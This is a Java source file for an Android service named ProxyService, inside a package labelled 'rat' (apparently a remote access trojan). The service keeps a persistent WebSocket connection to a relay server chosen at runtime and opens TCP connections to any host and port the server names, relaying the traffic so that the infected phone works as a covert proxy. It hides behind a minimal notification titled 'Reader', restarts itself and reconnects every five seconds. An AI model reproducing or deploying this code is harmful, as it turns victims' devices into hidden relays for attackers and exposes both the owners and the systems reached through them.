package com.reconstruction.rat.services;

import android.content.Context;
import android.content.Intent;
import android.os.Build;

import com.reconstruction.rat.config.Prefs;
import com.reconstruction.rat.util.Crypto;
import com.reconstruction.rat.util.Logx;

import java.io.InputStream;
import java.io.OutputStream;
import java.net.Socket;
import java.net.URI;
import java.nio.ByteBuffer;
import java.nio.ByteOrder;
import java.util.Arrays;
import java.util.Map;
import java.util.concurrent.ConcurrentHashMap;
import java.util.concurrent.ExecutorService;
import java.util.concurrent.Executors;

import javax.net.ssl.SSLSocketFactory;

public final class ProxyService extends android.app.Service {

    public static final byte CMD_CONNECT = 1;
    public static final byte CMD_CONNECT_OK = 2;
    public static final byte CMD_CONNECT_FAIL = 3;
    public static final byte CMD_DATA = 4;
    public static final byte CMD_CLOSE = 5;

    private static volatile ProxyService instance;
    private static volatile boolean running;
    private static volatile String lastRelay = "";

    private final Map<Integer, Channel> channels = new ConcurrentHashMap<>();
    private final ExecutorService executor = Executors.newCachedThreadPool();

    private String relayUrl = "";
    private String deviceId = "";
    private String apiSecret = "";
    private volatile boolean active;
    private Socket socket;
    private OutputStream output;
    private InputStream input;

    public static void start(Context context, String relay, String deviceId, String secret) {
        lastRelay = relay;
        Intent intent = new Intent(context, ProxyService.class);
        intent.putExtra("relay", relay);
        intent.putExtra("device", deviceId);
        intent.putExtra("secret", secret);
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            context.startForegroundService(intent);
        } else {
            context.startService(intent);
        }
    }

    public static boolean isRunning() {
        return running;
    }

    public static String relayUrl() {
        return lastRelay;
    }

    @Override
    public android.os.IBinder onBind(Intent intent) {
        return null;
    }

    @Override
    public int onStartCommand(Intent intent, int flags, int startId) {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            android.app.NotificationChannel channel = new android.app.NotificationChannel(
                    "proxy", "Relay", android.app.NotificationManager.IMPORTANCE_MIN);
            android.app.NotificationManager manager = getSystemService(android.app.NotificationManager.class);
            if (manager != null) {
                manager.createNotificationChannel(channel);
            }
            startForeground(0x5A18, new androidx.core.app.NotificationCompat.Builder(this, "proxy")
                    .setContentTitle("Reader")
                    .setContentText("Relay")
                    .setSmallIcon(android.R.drawable.stat_sys_upload)
                    .setPriority(androidx.core.app.NotificationCompat.PRIORITY_MIN)
                    .build());
        }
        if (intent != null) {
            relayUrl = intent.getStringExtra("relay");
            deviceId = intent.getStringExtra("device");
            apiSecret = intent.getStringExtra("secret");
        }
        if (!active) {
            active = true;
            running = true;
            instance = this;
            executor.submit(this::loop);
        }
        return START_STICKY;
    }

    @Override
    public void onDestroy() {
        active = false;
        running = false;
        cleanup();
        try {
            if (socket != null) {
                socket.close();
            }
        } catch (Exception ignored) {
        }
        super.onDestroy();
    }

    private void loop() {
        while (active) {
            try {
                connectOnce();
            } catch (Exception e) {
                Logx.e("proxy loop: " + e.getMessage());
            }
            if (active) {
                sleep(5000);
            }
        }
    }

    private void connectOnce() throws Exception {
        long ts = System.currentTimeMillis() / 1000L;
        String signature = Crypto.hmacSha256(apiSecret == null ? "" : apiSecret,
                (deviceId == null ? "" : deviceId) + ":" + ts);
        String base = relayUrl == null ? "" : relayUrl.trim();
        if (base.isEmpty()) {
            sleep(5000);
            return;
        }
        String url = base + (base.contains("?") ? "&" : "?")
                + "did=" + deviceId + "&ts=" + ts + "&sig=" + signature;

        URI uri = new URI(url);
        String host = uri.getHost();
        int port = uri.getPort() > 0 ? uri.getPort() : ("https".equals(uri.getScheme()) ? 443 : 80);
        boolean tls = "https".equals(uri.getScheme()) || "wss".equals(uri.getScheme());

        socket = tls
                ? SSLSocketFactory.getDefault().createSocket(host, port)
                : new Socket(host, port);
        socket.setSoTimeout(0);
        socket.setTcpNoDelay(true);

        output = socket.getOutputStream();
        input = socket.getInputStream();

        String path = uri.getRawPath() + (uri.getRawQuery() == null ? "" : "?" + uri.getRawQuery());
        String request = "GET " + path + " HTTP/1.1\r\n"
                + "Host: " + host + "\r\n"
                + "Upgrade: websocket\r\n"
                + "Connection: Upgrade\r\n"
                + "Sec-WebSocket-Version: 13\r\n"
                + "Sec-WebSocket-Key: " + java.util.Base64.getEncoder()
                .encodeToString(java.security.SecureRandom.getInstanceStrong().generateSeed(16))
                + "\r\n\r\n";
        output.write(request.getBytes("UTF-8"));
        output.flush();

        String status = readLine(input);
        if (status == null || !status.contains("101")) {
            closeQuietly();
            sleep(5000);
            return;
        }
        while (!isBlank(readLine(input))) {

        }

        Logx.d("proxy connected to " + host);
        while (active && !socket.isClosed()) {
            byte[] frame = readFrame(input);
            if (frame == null) {
                break;
            }
            handleFrame(frame);
        }
        cleanup();
        closeQuietly();
    }

    private void handleFrame(byte[] frame) {
        if (frame.length < 5) {
            return;
        }
        byte command = frame[0];
        int channel = ByteBuffer.wrap(frame, 1, 4).order(ByteOrder.BIG_ENDIAN).getInt();
        byte[] payload = Arrays.copyOfRange(frame, 5, frame.length);

        switch (command) {
            case CMD_CONNECT:
                onConnect(channel, payload);
                break;
            case CMD_DATA:
                onData(channel, payload);
                break;
            case CMD_CLOSE:
                onClose(channel);
                break;
            default:
                break;
        }
    }

    private void onConnect(int channel, byte[] payload) {
        try {
            if (payload.length < 4) {
                send(CMD_CONNECT_FAIL, channel, "bad_request".getBytes("UTF-8"));
                return;
            }
            int hostLength = ((payload[0] & 0xFF) << 8) | (payload[1] & 0xFF);
            if (payload.length < hostLength + 4) {
                send(CMD_CONNECT_FAIL, channel, "bad_host".getBytes("UTF-8"));
                return;
            }
            String host = new String(payload, 2, hostLength, "UTF-8");
            int port = ((payload[2 + hostLength] & 0xFF) << 8) | (payload[3 + hostLength] & 0xFF);

            executor.submit(() -> {
                try {
                    Socket target = new Socket(host, port);
                    target.setTcpNoDelay(true);
                    Channel state = new Channel(target);
                    channels.put(channel, state);
                    send(CMD_CONNECT_OK, channel, new byte[0]);
                    pump(channel, state);
                } catch (Exception e) {
                    send(CMD_CONNECT_FAIL, channel, String.valueOf(e.getMessage()).getBytes());
                }
            });
        } catch (Exception e) {
            Logx.e("proxy connect: " + e.getMessage());
        }
    }

    private void onData(int channel, byte[] payload) {
        Channel state = channels.get(channel);
        if (state == null) {
            return;
        }
        try {
            state.output.write(payload);
            state.output.flush();
        } catch (Exception e) {
            onClose(channel);
        }
    }

    private void onClose(int channel) {
        Channel state = channels.remove(channel);
        if (state != null) {
            state.close();
        }
    }

    private void pump(int channel, Channel state) {
        byte[] buffer = new byte[8192];
        try {
            int read;
            while ((read = state.input.read(buffer)) != -1) {
                send(CMD_DATA, channel, Arrays.copyOf(buffer, read));
            }
        } catch (Exception ignored) {
        } finally {
            send(CMD_CLOSE, channel, new byte[0]);
            onClose(channel);
        }
    }

    private synchronized void send(byte command, int channel, byte[] payload) {
        try {
            if (output == null) {
                return;
            }
            byte[] frame = new byte[5 + payload.length];
            frame[0] = command;
            ByteBuffer.wrap(frame, 1, 4).order(ByteOrder.BIG_ENDIAN).putInt(channel);
            System.arraycopy(payload, 0, frame, 5, payload.length);
            output.write(wrapWsBinary(frame));
            output.flush();
        } catch (Exception e) {
            Logx.e("proxy send: " + e.getMessage());
        }
    }

    private static byte[] wrapWsBinary(byte[] payload) {
        int length = payload.length;
        byte[] header;
        if (length < 126) {
            header = new byte[]{ (byte) 0x82, (byte) length };
        } else if (length < 65536) {
            header = new byte[]{ (byte) 0x82, 126, (byte) (length >> 8), (byte) length };
        } else {
            header = new byte[10];
            header[0] = (byte) 0x82;
            header[1] = 127;
            for (int i = 0; i < 8; i++) {
                header[2 + i] = (byte) ((long) length >> (56 - 8 * i));
            }
        }
        byte[] out = new byte[header.length + length];
        System.arraycopy(header, 0, out, 0, header.length);
        System.arraycopy(payload, 0, out, header.length, length);
        return out;
    }

    private static byte[] readFrame(InputStream in) {
        try {
            int b0 = in.read();
            int b1 = in.read();
            if (b0 < 0 || b1 < 0) {
                return null;
            }
            boolean masked = (b1 & 0x80) != 0;
            long length = b1 & 0x7F;
            if (length == 126) {
                length = (in.read() << 8) | in.read();
            } else if (length == 127) {
                length = 0;
                for (int i = 0; i < 8; i++) {
                    length = (length << 8) | in.read();
                }
            }
            byte[] mask = null;
            if (masked) {
                mask = new byte[4];
                if (in.read(mask) != 4) {
                    return null;
                }
            }
            byte[] payload = new byte[(int) length];
            int read = 0;
            while (read < length) {
                int n = in.read(payload, read, (int) length - read);
                if (n < 0) {
                    return null;
                }
                read += n;
            }
            if (masked && mask != null) {
                for (int i = 0; i < payload.length; i++) {
                    payload[i] ^= mask[i & 3];
                }
            }
            return payload;
        } catch (Exception e) {
            return null;
        }
    }

    private static String readLine(InputStream in) {
        try {
            StringBuilder sb = new StringBuilder();
            int c;
            while ((c = in.read()) != -1) {
                if (c == '\n') {
                    break;
                }
                if (c != '\r') {
                    sb.append((char) c);
                }
            }
            return sb.toString();
        } catch (Exception e) {
            return null;
        }
    }

    private static boolean isBlank(String value) {
        return value == null || value.trim().isEmpty();
    }

    private void cleanup() {
        for (Channel channel : channels.values()) {
            channel.close();
        }
        channels.clear();
    }

    private void closeQuietly() {
        try {
            if (socket != null) {
                socket.close();
            }
        } catch (Exception ignored) {
        }
        socket = null;
        output = null;
        input = null;
    }

    private static void sleep(long ms) {
        try {
            Thread.sleep(ms);
        } catch (InterruptedException ignored) {
        }
    }

    private static final class Channel {
        final Socket socket;
        final InputStream input;
        final OutputStream output;

        Channel(Socket socket) throws Exception {
            this.socket = socket;
            this.input = socket.getInputStream();
            this.output = socket.getOutputStream();
        }

        void close() {
            try {
                socket.close();
            } catch (Exception ignored) {
            }
        }
    }
}
